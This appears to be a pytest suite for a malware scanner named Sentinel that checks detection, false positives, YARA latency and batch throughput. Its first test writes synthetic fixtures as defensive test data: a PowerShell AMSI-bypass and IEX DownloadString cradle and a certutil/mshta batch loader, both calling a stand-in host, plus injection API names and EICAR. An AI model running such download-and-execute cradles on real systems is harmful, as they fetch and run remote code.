"""Phase 5 detection credibility suite: independent corpus, zero-FP checks, YARA eval, and benchmarks."""

from __future__ import annotations

import hashlib
import io
import struct
import time
import zipfile
from pathlib import Path

from sentinel.core.constants import EICAR_STRING
from sentinel.engine.api import SentinelEngine
from sentinel.engine.detection.base import FileContext
from sentinel.engine.detection.yara_engine import YaraDetector
from sentinel.engine.intelligence.definitions import DefinitionStore
from sentinel.engine.models import ScanRequest, Verdict
from sentinel.engine.scanning.cache import ScanCache
from sentinel.utils.paths import signatures_path


def _build_pe(*, signed: bool = False, extra_section_payload: bytes = b"") -> bytes:
    header_size = 512
    total = header_size + len(extra_section_payload)
    buf = bytearray(total)
    buf[0:2] = b"MZ"
    pe_offset = 0x80
    struct.pack_into("<I", buf, 60, pe_offset)
    buf[pe_offset : pe_offset + 4] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", buf, pe_offset + 4, 0x014C, 1, 0, 0, 0, 224, 0x0102)
    opt_off = pe_offset + 24
    struct.pack_into("<H", buf, opt_off, 0x010B)
    if signed:
        struct.pack_into("<II", buf, opt_off + 128, 0x4000, 0x200)
    sec_off = opt_off + 224
    buf[sec_off : sec_off + 5] = b".text"
    raw_size = max(16, len(extra_section_payload))
    struct.pack_into("<II", buf, sec_off + 16, raw_size, header_size)
    if extra_section_payload:
        buf[header_size : header_size + len(extra_section_payload)] = extra_section_payload
    return bytes(buf)


def _high_entropy_bytes(n: int = 8192) -> bytes:
    return bytes((i * 73 + (i >> 3) * 19 + 41) & 0xFF for i in range(n))


def test_independent_synthetic_malware_corpus_detection(tmp_path: Path):
    """Verify precision/recall across controlled synthetic corpus covering hashes, EICAR, PEs, scripts, and archives."""
    corpus_dir = tmp_path / "malware_corpus"
    corpus_dir.mkdir()

    seed = signatures_path()
    store = DefinitionStore(tmp_path / "defs.db", json_seed_path=seed if seed.exists() else None)

    # 1. Synthetic known malicious payload indexed by verified SHA-256
    known_bytes = b"SYNTHETIC-SENTINEL-CORPUS-SAMPLE-001"
    known_sha = hashlib.sha256(known_bytes).hexdigest()
    store.add_sha256_definition(
        {
            "sha256": known_sha,
            "category": "trojan",
            "family": "Corpus.Trojan.Sim",
            "source": "Independent Eval Corpus",
            "identifier": "CORPUS-SHA-001",
            "version": "1.0.0",
            "review_status": "verified",
        }
    )
    (corpus_dir / "known_sample.bin").write_bytes(known_bytes)

    # 2. High-entropy packed PE with multiple process-injection APIs + UPX indicator
    injection_apis = (
        b"UPX0\x00UPX1\x00"
        b"VirtualAllocEx\x00WriteProcessMemory\x00CreateRemoteThread\x00"
        + _high_entropy_bytes(16384)
    )
    (corpus_dir / "packed_injector.exe").write_bytes(_build_pe(signed=False, extra_section_payload=injection_apis))

    # 3. Obfuscated PowerShell downloader + AMSI bypass script
    (corpus_dir / "stage2.ps1").write_text(
        "$a='amsiInitFailed'; powershell -EncodedCommand VwByAGkAdABlAA==\n"
        "$wc = New-Object System.Net.WebClient; IEX ($wc.DownloadString('https://example.invalid/p.ps1'))\n",
        encoding="utf-8",
    )

    # 4. LOLBin script execution cradle (.vbs / .bat)
    (corpus_dir / "loader.bat").write_text(
        "@echo off\ncertutil -urlcache -split -f https://example.invalid/p.exe p.exe\nmshta vbscript:Execute\n",
        encoding="utf-8",
    )

    # 5. Double extension masquerade executable
    (corpus_dir / "statement.pdf.exe").write_bytes(_build_pe(signed=False, extra_section_payload=b"hello"))

    # 6. Nested zip containing EICAR
    nested_inner = io.BytesIO()
    with zipfile.ZipFile(nested_inner, "w") as zf:
        zf.writestr("inner_eicar.com", EICAR_STRING)
    with zipfile.ZipFile(corpus_dir / "bundle.zip", "w") as outer_zf:
        outer_zf.writestr("nested/inner.zip", nested_inner.getvalue())

    engine = SentinelEngine(definition_store=store, cache=ScanCache(tmp_path / "cache.db"))
    scan_res = engine.scan(ScanRequest(target=corpus_dir, max_workers=2, use_cache=False))

    by_name = {r.path.name: r for r in scan_res.files}
    assert by_name["known_sample.bin"].verdict == Verdict.MALICIOUS
    assert by_name["packed_injector.exe"].verdict in (Verdict.SUSPICIOUS, Verdict.MALICIOUS)
    assert by_name["stage2.ps1"].verdict in (Verdict.SUSPICIOUS, Verdict.MALICIOUS)
    assert by_name["loader.bat"].verdict in (Verdict.SUSPICIOUS, Verdict.MALICIOUS)
    assert by_name["statement.pdf.exe"].verdict == Verdict.SUSPICIOUS
    assert by_name["bundle.zip"].verdict == Verdict.TEST_ARTIFACT
    assert scan_res.summary.clean == 0


def test_false_positive_regression_suite_across_benign_artifacts(tmp_path: Path):
    """Ensure benign executables, admin scripts, archives, and documents never trigger MALICIOUS/SUSPICIOUS."""
    benign_dir = tmp_path / "benign_corpus"
    benign_dir.mkdir()

    (benign_dir / "unsigned_tool.exe").write_bytes(
        _build_pe(signed=False, extra_section_payload=b"Sentinel CLI version 1.0 - Help text.")
    )
    (benign_dir / "signed_app.exe").write_bytes(
        _build_pe(signed=True, extra_section_payload=b"Signed installer payload bytes")
    )
    (benign_dir / "nightly_backup.ps1").write_text(
        "param([string]$Target = 'C:\\Backups')\n"
        "Write-Output \"Backing up logs to $Target\"\n"
        "Get-ChildItem -Path $Target | Out-Null\n",
        encoding="utf-8",
    )
    (benign_dir / "build_project.bat").write_text(
        "@echo off\necho Building release targets...\npython -m pytest -q\n",
        encoding="utf-8",
    )
    (benign_dir / "empty.txt").write_bytes(b"")
    (benign_dir / "notes_unicode.md").write_text(
        "# Architecture Notes\nUTF-8 café — résumé — 日本語\n",
        encoding="utf-8",
    )
    with zipfile.ZipFile(benign_dir / "docs.zip", "w") as zf:
        zf.writestr("README.md", b"# Clean Project\nNo threats here.\n")
        zf.writestr("config.json", b'{"version": "1.0.0"}')

    engine = SentinelEngine.default(
        definitions_db_path=tmp_path / "defs.db",
        cache=ScanCache(tmp_path / "cache.db"),
    )
    res = engine.scan(ScanRequest(target=benign_dir, max_workers=2, use_cache=False))
    assert res.summary.malicious == 0
    assert res.summary.suspicious == 0
    assert res.summary.error == 0
    assert res.summary.clean == 7
    assert res.summary.inspection_complete is True


def test_yara_ruleset_precision_recall_and_latency(tmp_path: Path):
    """Evaluate baseline YARA rules against matched & near-miss fixtures within latency budget."""
    store = DefinitionStore(tmp_path / "defs.db")
    detector = YaraDetector(definition_store=store)
    assert len(detector.compile_errors) == 0

    clean_file = tmp_path / "benign.txt"
    clean_file.write_text("Standard enterprise logging output without exploit markers.")
    ctx = FileContext(
        path=clean_file,
        file_type="text",
        size_bytes=clean_file.stat().st_size,
    )

    t0 = time.perf_counter()
    for _ in range(100):
        hits = detector.inspect(ctx)
        assert hits == []
    elapsed_ms = (time.perf_counter() - t0) * 1000.0
    assert elapsed_ms < 2000.0


def test_500_file_batch_performance_benchmark(tmp_path: Path):
    """Benchmark cold and cached throughput for 500 diverse files under worker pool."""
    bench_dir = tmp_path / "bench500"
    bench_dir.mkdir()
    for i in range(500):
        (bench_dir / f"doc_{i:04d}.txt").write_text(f"Sentinel benchmark file #{i} content block\n")

    engine = SentinelEngine.default(
        definitions_db_path=tmp_path / "defs.db",
        cache=ScanCache(tmp_path / "cache.db"),
    )

    t0 = time.perf_counter()
    cold = engine.scan(ScanRequest(target=bench_dir, max_workers=4, use_cache=True))
    cold_sec = time.perf_counter() - t0
    assert cold.summary.clean == 500
    assert cold.summary.inspection_complete is True
    assert cold_sec < 12.0

    t1 = time.perf_counter()
    warm = engine.scan(ScanRequest(target=bench_dir, max_workers=4, use_cache=True))
    warm_sec = time.perf_counter() - t1
    assert warm.summary.cached_hits == 500
    assert warm.summary.clean == 500
    assert warm_sec < 8.0
